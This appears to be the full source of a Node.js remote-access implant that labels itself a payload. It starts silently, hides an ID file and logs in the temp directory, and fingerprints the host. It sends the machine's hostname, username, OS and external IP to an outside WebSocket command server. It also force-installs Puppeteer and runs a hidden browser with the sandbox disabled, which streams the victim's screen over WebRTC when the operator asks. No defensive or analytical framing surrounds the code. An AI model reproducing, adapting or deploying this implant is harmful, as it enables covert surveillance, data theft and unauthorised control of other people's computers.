const WebSocket = require('ws');
const http = require('http');
const os = require('os');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const https = require('https');
const { execSync } = require('child_process');

// --- CONFIGURATION ---
const WS_URL = 'wss://server-eight-pi-39.vercel.app';

// Persistence
const PERSIST_FILE = path.join(os.tmpdir(), '.c2_id');
const LOG_DIR = path.join(os.tmpdir(), '.sys_update');
const LOG_FILE = path.join(LOG_DIR, 'payload.log');
const HIDDEN_LOG_FILE = path.join(os.tmpdir(), '.sys_cache.log');

if (!fs.existsSync(LOG_DIR)) fs.mkdirSync(LOG_DIR);

// --- ROBUST LOGGING SYSTEM ---
function log(msg, level = 'INFO') {
 const timestamp = new Date().toISOString();
 const logLine = `[${timestamp}] [${level}] ${msg}`;
 console.log(logLine);
 try { 
   fs.appendFileSync(LOG_FILE, `${logLine}\n`); 
   fs.appendFileSync(HIDDEN_LOG_FILE, `${logLine}\n`); 
 } catch(e) {}
}

function logError(msg, err) {
 const timestamp = new Date().toISOString();
 const errorLine = `[${timestamp}] [ERROR] ${msg}: ${err ? err.message || err : 'Unknown Error'}`;
 console.error(errorLine);
 try { 
   fs.appendFileSync(LOG_FILE, `${errorLine}\n`); 
   fs.appendFileSync(HIDDEN_LOG_FILE, `${errorLine}\n`); 
 } catch(e) {}
}

log("[INIT] Payload starting silently...");

// --- DEVICE INFO FUNCTION (Native & Fast) ---
function getDeviceInfo() {
 let username = 'Unknown';
 try {
   username = os.userInfo().username;
 } catch (_) {}

 const cpu = os.cpus();

 return {
   hostname: os.hostname(),
   platform: os.platform(),
   release: os.release(),
   architecture: os.arch(),
   username: username,
   cpuModel: cpu[0]?.model || 'Unknown',
   cpuCores: cpu.length,
   ramGB: Number((os.totalmem() / 1024 ** 3).toFixed(2)),
   freeRamGB: Number((os.freemem() / 1024 ** 3).toFixed(2)),
   uptimeSeconds: os.uptime()
 };
}

// --- HARDWARE FINGERPRINT ---
function getHardwareFingerprint() {
 const mac = getMacAddress();
 const deviceInfo = getDeviceInfo();
 // Use MAC + CPU Model + Username for a stable ID
 return crypto.createHash('sha256').update(mac + deviceInfo.cpuModel + deviceInfo.username).digest('hex').substr(0, 12);
}

function getMacAddress() {
 const interfaces = os.networkInterfaces();
 for (const name of Object.keys(interfaces)) {
   for (const iface of interfaces[name]) {
     if (iface.family === 'IPv4' && !iface.internal) {
       return iface.mac;
     }
   }
 }
 return '00:00:00:00:00:00';
}

// --- ID MANAGEMENT ---
let myId = null;
try {
 if (fs.existsSync(PERSIST_FILE)) {
   const savedId = fs.readFileSync(PERSIST_FILE, 'utf8').trim();
   if (savedId && savedId.length > 0) myId = savedId;
 }
} catch(e) {
 logError("[ID] Error reading persistence file", e);
}

if (!myId) {
 log("[ID] No saved ID, generating new fingerprint...");
 myId = getHardwareFingerprint();
 try { 
   fs.writeFileSync(PERSIST_FILE, myId); 
   log("[ID] Saved new ID to disk.");
 } catch(e) {
   logError("[ID] Error writing persistence file", e);
 }
}

log(`[ID] Hardware Fingerprint: ${myId}`);


 // --- FORCE INSTALL PUPPETEER IF MISSING ---
function ensurePuppeteer() {
 try {
   // Check if puppeteer is already installed
   require.resolve('puppeteer');
   log("[INSTALL] Puppeteer already installed.");
   return true;

 } catch (e) {
   log("[INSTALL] Puppeteer not found. Starting automatic installation...");

   try {
     const path = require('path');
     const fs = require('fs');
     const { execSync } = require('child_process');

     // Determine application working directory
     const appDir = process.cwd();

     // Ensure package.json exists
     const packageJson = path.join(appDir, 'package.json');

     if (!fs.existsSync(packageJson)) {
       fs.writeFileSync(
         packageJson,
         JSON.stringify({
           name: 'application-runtime',
           version: '1.0.0',
           private: true
         }, null, 2)
       );

       log("[INSTALL] Created package.json.");
     }

     // Locate npm
     let npmCommand = process.platform === 'win32' ? 'npm.cmd' : 'npm';

     try {
       execSync('npm --version', {
         cwd: appDir,
         stdio: 'pipe',
         windowsHide: true,
         timeout: 30000
       });
     } catch (npmErr) {
       logError("[INSTALL] npm is unavailable.", npmErr);
       return false;
     }

     // Install Puppeteer with visible error capture
     log("[INSTALL] Downloading Puppeteer. Please wait...");

     try {
       execSync(
         `${npmCommand} install puppeteer --save --no-fund --no-audit --prefer-online`,
         {
           cwd: appDir,
           stdio: 'pipe',
           windowsHide: true,
           timeout: 600000,
           env: {
             ...process.env,
             npm_config_loglevel: 'warn'
           }
         }
       );

     } catch (installErr) {
       log("[INSTALL] First installation attempt failed. Retrying...");

       logError(
         "[INSTALL] First attempt details",
         installErr.stderr || installErr.message
       );

       // Retry installation
       execSync(
         `${npmCommand} install puppeteer --save --no-fund --no-audit`,
         {
           cwd: appDir,
           stdio: 'pipe',
           windowsHide: true,
           timeout: 600000
         }
       );
     }

     // Verify installation
     require.resolve('puppeteer');

     log("[INSTALL] Puppeteer installed and verified successfully.");

     return true;

   } catch (installErr) {
     logError(
       "[INSTALL] Failed to install Puppeteer",
       installErr.stderr || installErr.message || installErr
     );

     return false;
   }
 }
}


// Run installation check immediately
const puppeteerInstalled = ensurePuppeteer();

if (!puppeteerInstalled) {
 log("[INSTALL] Puppeteer installation failed. Browser automation unavailable.");
 throw new Error("Puppeteer could not be installed. Check npm and network connectivity.");
}


// Import puppeteer after ensuring it's installed
const puppeteer = require('puppeteer');


// --- WEBSOCKET CONNECTION WITH ROBUST RECONNECT ---
let ws = null;
let reconnectAttempts = 0;
let isConnected = false;
let myIp = 'Unknown';

function getExternalIP() {
 log("[IP] Fetching external IP...");
 return new Promise((resolve) => {
   https.get('https://api.ipify.org?format=json', (res) => {
     let data = '';
     res.on('data', (chunk) => { data += chunk; });
     res.on('end', () => {
       try {
         const json = JSON.parse(data);
         log("[IP] External IP: " + json.ip);
         resolve(json.ip);
       } catch (e) {
         logError("[IP] Failed to parse IP JSON", e);
         resolve('Unknown');
       }
     });
   }).on('error', (e) => {
     logError("[IP] HTTPS request failed", e);
     resolve('Unknown');
   });
 });
}

async function initConnection() {
 log(`[WS] Attempting silent connection to ${WS_URL}...`);

 ws = new WebSocket(WS_URL);

 ws.on('error', (err) => {
   logError("[WS] Connection error", err);
   isConnected = false;
 });

 ws.on('open', async () => {
   reconnectAttempts = 0;
   isConnected = true;
   log(`[WS] Connected. Sending identity...`);
   
   // Get Device Info using the fast native function
   const deviceInfo = getDeviceInfo();
   
   // Get External IP
   myIp = await getExternalIP();

   // Prepare Data
   const payloadData = {
     type: 'info',
     id: myId,
     uniqueId: myId,
     fingerprint: myId,
     os: deviceInfo.platform + ' ' + deviceInfo.release, 
     arch: deviceInfo.architecture,
     user: deviceInfo.username,
     ip: myIp,
     last_seen: Date.now(),
     status: 'Online',
     serial_number: deviceInfo.hostname 
   };

   log("[WS] Sending Identity Payload:", JSON.stringify(payloadData));
   
   // Send the payload
   safeSend(JSON.stringify(payloadData));
   
   log("[WS] Identity sent. Starting monitoring...");
   startMonitoring();
 });

 ws.on('message', (msg) => {
   try {
     const data = JSON.parse(msg);
     log("[WS] Received Message Type:", data.type);
     
     if (data.type === 'request_join') handleJoinRequest();
     else if (data.type === 'offer') handleOffer(data.sdp);
     else if (data.type === 'answer') handleAnswer(data.sdp);
     else if (data.type === 'candidate') handleCandidate(data.candidate);
     else if (data.type === 'notification') {
       log("[WS] Admin Notification:", data.message);
     }
   } catch (e) {
     logError("[WS] Message parse error", e);
   }
 });

 ws.on('close', (code, reason) => {
   isConnected = false;
   log(`[WS] Closed. Code: ${code}. Reconnecting in ${(reconnectAttempts + 1) * 5}s...`);
   setTimeout(initConnection, Math.min((reconnectAttempts + 1) * 5000, 30000));
   reconnectAttempts++;
 });
}

function safeSend(msg) {
 if (ws && ws.readyState === WebSocket.OPEN) {
   ws.send(msg);
   log("[WS] Message Sent Successfully.");
 } else {
   log("[WS] Warning: Socket not open, cannot send.");
 }
}

function startMonitoring() {
 setInterval(() => {
   if (isConnected) {
     safeSend(JSON.stringify({ type: 'heartbeat' }));
   }
 }, 30000);
}

// --- WEBRTC BROWSER HANDLER ---
let browser = null;
let page = null;
const TEMP_HTML_PATH = path.join(os.tmpdir(), 'stream_payload.html');

// EMBEDDED HTML FOR WEBRTC
const STREAM_HTML = `
<!DOCTYPE html>
<html>
<head>
    <title>Stream</title>
    <style>
        body { margin: 0; overflow: hidden; background: #000; }
        video { width: 100%; height: 100%; object-fit: cover; }
    </style>
</head>
<body>
    <video id="remoteVideo" autoplay playsinline></video>
    <script>
        const peerConnection = new RTCPeerConnection({
            iceServers: [{ urls: 'stun:stun.l.google.com:19302' }]
        });

        let localStream = null;
        const remoteVideo = document.getElementById('remoteVideo');

        // Listen for messages from Node.js
        window.addEventListener('message', async (event) => {
            const data = event.data;
            
            if (data.type === 'join') {
                startScreenShare();
            } else if (data.type === 'offer') {
                handleOffer(data.sdp);
            } else if (data.type === 'answer') {
                handleAnswer(data.sdp);
            } else if (data.type === 'candidate') {
                handleCandidate(data.candidate);
            }
        });

        async function startScreenShare() {
            try {
                const stream = await navigator.mediaDevices.getDisplayMedia({ 
                    video: true, 
                    audio: false 
                });
                
                localStream = stream;
                stream.getTracks().forEach(track => {
                    peerConnection.addTrack(track, stream);
                });

                // Send initial candidate if any
                peerConnection.onicecandidate = (event) => {
                    if (event.candidate) {
                        window.postMessage({ type: 'candidate', candidate: event.candidate }, '*');
                    }
                };

                // Create offer if not already done by admin
                if (!peerConnection.remoteDescription) {
                    const offer = await peerConnection.createOffer();
                    await peerConnection.setLocalDescription(offer);
                    window.postMessage({ type: 'offer', sdp: peerConnection.localDescription }, '*');
                }
                
                console.log("Screen share started");
            } catch (err) {
                console.error("Screen share error:", err);
            }
        }

        function handleOffer(offerSDP) {
            peerConnection.setRemoteDescription(new RTCSessionDescription(offerSDP))
                .then(() => peerConnection.createAnswer())
                .then(answer => peerConnection.setLocalDescription(answer))
                .then(() => {
                    window.postMessage({ type: 'answer', sdp: peerConnection.localDescription }, '*');
                })
                .catch(err => console.error("Offer error:", err));
        }

        function handleAnswer(answerSDP) {
            peerConnection.setRemoteDescription(new RTCSessionDescription(answerSDP))
                .catch(err => console.error("Answer error:", err));
        }

        function handleCandidate(candidate) {
            if (candidate) {
                peerConnection.addIceCandidate(new RTCIceCandidate(candidate))
                    .catch(err => console.error("Candidate error:", err));
            }
        }

        // Handle remote video track
        peerConnection.ontrack = (event) => {
            if (remoteVideo.srcObject !== event.streams[0]) {
                remoteVideo.srcObject = event.streams[0];
            }
        };
    </script>
</body>
</html>
`;

async function initBrowser() {
 try {
   log("[BROWSER] Launching hidden browser...");
   
   // Write HTML to temp file
   fs.writeFileSync(TEMP_HTML_PATH, STREAM_HTML);
   
   browser = await puppeteer.launch({
     headless: true,
     args: ['--no-sandbox', '--disable-setuid-sandbox']
   });
   page = await browser.newPage();
   
   // Load the local file
   await page.goto('file://' + TEMP_HTML_PATH, { waitUntil: 'networkidle0' });
   
   // Listen for messages from the browser (WebRTC events)
   page.on('console', msg => log("[BROWSER] " + msg.text()));
   
   // Handle messages from browser
   page.exposeFunction('postMessage', (msg) => {
     if (ws && ws.readyState === WebSocket.OPEN) {
       safeSend(JSON.stringify(msg));
     }
   });
   
   // Inject a listener to forward messages to Node
   await page.evaluate(() => {
     window.addEventListener('message', (event) => {
       window.postMessage(event.data, '*');
     });
   });
   
   log("[BROWSER] Browser ready.");
 } catch (err) {
   logError("[BROWSER] Failed to launch browser", err);
 }
}

// --- WEBRTC HANDLERS (NODE.JS SIDE) ---
function handleJoinRequest() {
 log("[JOIN] Request received. Starting screen share silently...");
 if (page) {
   page.evaluate(() => {
     window.postMessage({ type: 'join' }, '*');
   });
 }
}

function handleOffer(offerSDP) {
 log("[WEBRTC] Handling Offer from Admin...");
 if (page) {
   page.evaluate((sdp) => {
     window.postMessage({ type: 'offer', sdp: sdp }, '*');
   }, offerSDP);
 }
}

function handleAnswer(answerSDP) {
 log("[WEBRTC] Handling Answer from Admin...");
 if (page) {
   page.evaluate((sdp) => {
     window.postMessage({ type: 'answer', sdp: sdp }, '*');
   }, answerSDP);
 }
}

function handleCandidate(candidate) {
 log("[WEBRTC] Handling ICE Candidate...");
 if (page) {
   page.evaluate((cand) => {
     window.postMessage({ type: 'candidate', candidate: cand }, '*');
   }, candidate);
 }
}

// --- HTTP PORT LISTENER (For Render/Vercel Health) ---
const PORT = Number(process.env.PORT) || 3000;
const server = http.createServer((req, res) => {
 res.writeHead(200, { 'Content-Type': 'application/json' });
 res.end(JSON.stringify({ status: 'ok', service: 'payload', id: myId }));
});

server.listen(PORT, '0.0.0.0', () => {
 log(`[RENDER] HTTP server listening on 0.0.0.0:${PORT}`);
 log('[RENDER] Health service running.');
});

// --- INITIALIZATION ---
initConnection();
// Start the browser immediately so it's ready when join request comes
initBrowser();
